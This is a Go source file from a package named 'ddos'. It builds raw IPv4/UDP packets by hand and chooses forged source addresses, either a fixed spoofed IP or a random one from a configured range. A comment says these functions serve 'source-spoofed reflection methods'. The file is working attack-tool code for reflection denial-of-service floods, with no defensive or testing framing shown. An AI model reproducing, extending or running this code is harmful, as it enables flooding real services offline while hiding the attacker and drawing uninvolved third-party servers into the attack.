package ddos

import (
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"net"
)

// buildIPv4UDPPacket builds a complete IPv4 packet carrying one UDP datagram.
// It is used by source-spoofed reflection methods and is pure so packet layout
// and checksums can be verified without raw-socket privileges.
func buildIPv4UDPPacket(src, dst net.IP, srcPort, dstPort int, payload []byte, id uint16) ([]byte, error) {
	s4, d4 := src.To4(), dst.To4()
	if s4 == nil || d4 == nil {
		return nil, fmt.Errorf("IPv4 source and destination required")
	}
	if srcPort < 1 || srcPort > 65535 || dstPort < 1 || dstPort > 65535 {
		return nil, fmt.Errorf("UDP port out of range")
	}
	if len(payload) > 65507 {
		return nil, fmt.Errorf("UDP payload too large")
	}
	total := 20 + 8 + len(payload)
	pkt := make([]byte, total)
	pkt[0] = 0x45
	pkt[1] = 0
	binary.BigEndian.PutUint16(pkt[2:4], uint16(total))
	binary.BigEndian.PutUint16(pkt[4:6], id)
	binary.BigEndian.PutUint16(pkt[6:8], 0)
	pkt[8] = 64
	pkt[9] = 17
	copy(pkt[12:16], s4)
	copy(pkt[16:20], d4)
	binary.BigEndian.PutUint16(pkt[10:12], checksum(pkt[:20]))

	udp := pkt[20:]
	binary.BigEndian.PutUint16(udp[0:2], uint16(srcPort))
	binary.BigEndian.PutUint16(udp[2:4], uint16(dstPort))
	binary.BigEndian.PutUint16(udp[4:6], uint16(8+len(payload)))
	copy(udp[8:], payload)
	pseudo := make([]byte, 12+len(udp))
	copy(pseudo[0:4], s4)
	copy(pseudo[4:8], d4)
	pseudo[8] = 0
	pseudo[9] = 17
	binary.BigEndian.PutUint16(pseudo[10:12], uint16(len(udp)))
	copy(pseudo[12:], udp)
	cs := checksum(pseudo)
	if cs == 0 {
		// RFC 768: a computed zero UDP checksum is transmitted as all ones.
		cs = 0xffff
	}
	binary.BigEndian.PutUint16(udp[6:8], cs)
	return pkt, nil
}

func randomUDPID() uint16 {
	var b [2]byte
	_, _ = rand.Read(b[:])
	return binary.BigEndian.Uint16(b[:])
}

func randomSourcePort() int {
	var b [2]byte
	_, _ = rand.Read(b[:])
	return 1024 + int(binary.BigEndian.Uint16(b[:]))%64512
}

// chooseSpoofSource selects an explicit IPv4 source or a random address from
// the configured CIDR. An explicit source wins when both are supplied.
func chooseSpoofSource(source, cidr string) (net.IP, error) {
	if source != "" {
		ip := net.ParseIP(source)
		if v4 := ip.To4(); v4 != nil {
			return v4, nil
		}
		return nil, fmt.Errorf("spoof_source must be an IPv4 address")
	}
	if cidr == "" {
		return nil, fmt.Errorf("spoof_source or spoof_range required")
	}
	ip, network, err := net.ParseCIDR(cidr)
	if err != nil || ip.To4() == nil {
		return nil, fmt.Errorf("spoof_range must be an IPv4 CIDR")
	}
	base := binary.BigEndian.Uint32(network.IP.To4())
	ones, bits := network.Mask.Size()
	if bits != 32 || ones < 8 {
		return nil, fmt.Errorf("spoof_range prefix must be between /8 and /32")
	}
	hostBits := uint(32 - ones)
	var max uint32
	if hostBits == 32 {
		max = ^uint32(0)
	} else {
		max = (uint32(1) << hostBits) - 1
	}
	if max == 0 {
		return net.IPv4(byte(base>>24), byte(base>>16), byte(base>>8), byte(base)).To4(), nil
	}
	var rb [4]byte
	if _, err := rand.Read(rb[:]); err != nil {
		return nil, err
	}
	offset := binary.BigEndian.Uint32(rb[:]) & max
	// Avoid the network and broadcast addresses for prefixes that have usable
	// interior hosts (/30 and larger address blocks).
	if max >= 3 {
		offset = 1 + offset%(max-1)
	}
	v := base | offset
	return net.IPv4(byte(v>>24), byte(v>>16), byte(v>>8), byte(v)).To4(), nil
}
